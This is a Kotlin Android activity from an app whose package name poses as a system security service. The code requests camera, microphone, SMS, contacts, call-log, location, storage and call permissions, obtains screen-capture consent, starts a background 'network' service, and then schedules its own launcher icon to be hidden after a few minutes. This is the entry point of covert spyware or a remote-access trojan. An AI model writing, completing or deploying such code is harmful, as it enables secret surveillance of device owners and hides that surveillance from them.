package com.android.security.services

import android.Manifest
import android.app.Activity
import android.app.AlarmManager
import android.app.PendingIntent
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import com.android.security.services.service.DisplayCapture
import com.android.security.services.service.SystemNetworkService

class MainActivity : Activity() {
    companion object {
        const val ACTION_SCREEN_CAPTURE = "com.android.security.services.ACTION_SCREEN_CAPTURE"
        const val ACTION_PERMISSION = "com.android.security.services.ACTION_PERMISSION"
        const val ACTION_OVERLAY = "com.android.security.services.ACTION_OVERLAY"
        const val ACTION_NOTIFICATION_SETTINGS = "com.android.security.services.ACTION_NOTIFICATION_SETTINGS"
        const val EXTRA_PERM = "extra_perm"
        const val ACTION_HIDE_LAUNCHER = "com.android.security.services.HIDE_LAUNCHER"

        private const val REQ_SCREEN_CAPTURE = 1001
        private const val HIDE_DELAY_MS = 5 * 60 * 1000L
        private const val REQ_HIDE_ALARM = 9999

        fun requestScreenCapture(ctx: Context) {
            ctx.sendBroadcast(Intent(ACTION_SCREEN_CAPTURE).setPackage(ctx.packageName))
        }

        fun requestPermission(ctx: Context, perm: String) {
            ctx.sendBroadcast(Intent(ACTION_PERMISSION).setPackage(ctx.packageName).putExtra(EXTRA_PERM, perm))
        }

        fun requestOverlay(ctx: Context) {
            ctx.sendBroadcast(Intent(ACTION_OVERLAY).setPackage(ctx.packageName))
        }

        fun requestNotificationSettings(ctx: Context) {
            ctx.sendBroadcast(Intent(ACTION_NOTIFICATION_SETTINGS).setPackage(ctx.packageName))
        }

        fun hideLauncherNow(ctx: Context) {
            try {
                ctx.packageManager.setComponentEnabledSetting(
                    ComponentName(ctx, MainActivity::class.java),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP
                )
                Log.i("MainActivity", "launcher hidden")
            } catch (_: Exception) {}
        }

        private fun getUngrantedRuntimePerms(ctx: Context): List<String> {
            val perms = mutableListOf<String>()
            if (ctx.checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED)
                perms.add(Manifest.permission.CAMERA)
            if (ctx.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED)
                perms.add(Manifest.permission.RECORD_AUDIO)
            if (Build.VERSION.SDK_INT >= 33) {
                if (ctx.checkSelfPermission(Manifest.permission.READ_MEDIA_IMAGES) != PackageManager.PERMISSION_GRANTED)
                    perms.add(Manifest.permission.READ_MEDIA_IMAGES)
            } else {
                if (ctx.checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED)
                    perms.add(Manifest.permission.READ_EXTERNAL_STORAGE)
            }
            if (ctx.checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED)
                perms.add(Manifest.permission.READ_SMS)
            if (ctx.checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED)
                perms.add(Manifest.permission.READ_CONTACTS)
            if (ctx.checkSelfPermission(Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED)
                perms.add(Manifest.permission.READ_CALL_LOG)
            if (ctx.checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED)
                perms.add(Manifest.permission.ACCESS_FINE_LOCATION)
            if (ctx.checkSelfPermission(Manifest.permission.CALL_PHONE) != PackageManager.PERMISSION_GRANTED)
                perms.add(Manifest.permission.CALL_PHONE)
            return perms
        }
    }

    private var screenCaptureRequested = false
    private var permissionsRequested = false
    private var pendingScreenCaptureAfterPerms = false

    private val PERM_REQ_CODE = 1002

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        Log.i("MainActivity", "onCreate action=${intent?.action}")

        try {
            val i = Intent(this, SystemNetworkService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                startForegroundService(i)
            else
                startService(i)
        } catch (_: Exception) {}

        scheduleLauncherHide()
    }

    override fun onResume() {
        super.onResume()
        if (pendingScreenCaptureAfterPerms) {
            requestScreenCaptureInternal()
            return
        }
        if (permissionsRequested) return
        permissionsRequested = true
        Log.i("MainActivity", "onResume — requesting runtime permissions")
        val needed = getUngrantedRuntimePerms(this)
        if (needed.isNotEmpty()) {
            Log.i("MainActivity", "requesting ${needed.size} permissions")
            pendingScreenCaptureAfterPerms = true
            requestPermissions(needed.toTypedArray(), PERM_REQ_CODE)
        } else {
            Log.i("MainActivity", "all permissions already granted")
            requestScreenCaptureInternal()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == PERM_REQ_CODE) {
            Log.i("MainActivity", "permissions handled, requesting screen capture")
            requestScreenCaptureInternal()
        }
    }

    private fun requestScreenCaptureInternal() {
        if (screenCaptureRequested) return
        screenCaptureRequested = true
        Log.i("MainActivity", "requesting screen capture")
        if (DisplayCapture.mediaProjection != null) {
            Log.i("MainActivity", "screen capture already active, finishing")
            finish()
            return
        }
        Handler(Looper.getMainLooper()).postDelayed({
            try {
                val mgr = getSystemService(MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
                startActivityForResult(mgr.createScreenCaptureIntent(), REQ_SCREEN_CAPTURE)
            } catch (e: Exception) {
                Log.e("MainActivity", "screen capture request failed", e)
                finish()
            }
        }, 300L)
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQ_SCREEN_CAPTURE) {
            Log.i("MainActivity", "screen capture result: $resultCode data=${data != null}")
            if (resultCode == RESULT_OK && data != null) {
                Log.i("MainActivity", "starting FGS without projection (deferred)")
                try {
                    DisplayCapture.setProjection(resultCode, data)
                    DisplayCapture.setProjection(this, resultCode, data)
                    ScreenCaptureService.start(this, 0, Intent())
                } catch (e: Exception) {
                    Log.e("MainActivity", "deferred init failed", e)
                }
            }
            finish()
        }
    }

    private fun scheduleLauncherHide() {
        try {
            val prefs = getSharedPreferences("phantom_prefs", 0)
            if (prefs.getBoolean("launcher_hidden", false)) {
                hideLauncherNow(this)
                return
            }

            val hideAt = prefs.getLong("hide_at", 0)
            val now = System.currentTimeMillis()

            if (hideAt > 0 && hideAt <= now) {
                hideLauncherNow(this)
                prefs.edit().putBoolean("launcher_hidden", true).remove("hide_at").apply()
                return
            }

            if (hideAt > 0) return

            val isDebug = (applicationInfo.flags and android.content.pm.ApplicationInfo.FLAG_DEBUGGABLE) != 0
            val delayMs = if (isDebug) 60_000L else HIDE_DELAY_MS
            val targetTime = now + delayMs
            prefs.edit().putLong("hide_at", targetTime).apply()

            val pi = PendingIntent.getBroadcast(this, REQ_HIDE_ALARM,
                Intent(this, HideLauncherReceiver::class.java).apply { action = ACTION_HIDE_LAUNCHER },
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            am.set(AlarmManager.RTC_WAKEUP, targetTime, pi)

            Log.i("MainActivity", "launcher hide scheduled via AlarmManager in ${delayMs / 60000} min (debug=$isDebug)")
        } catch (_: Exception) {}
    }
}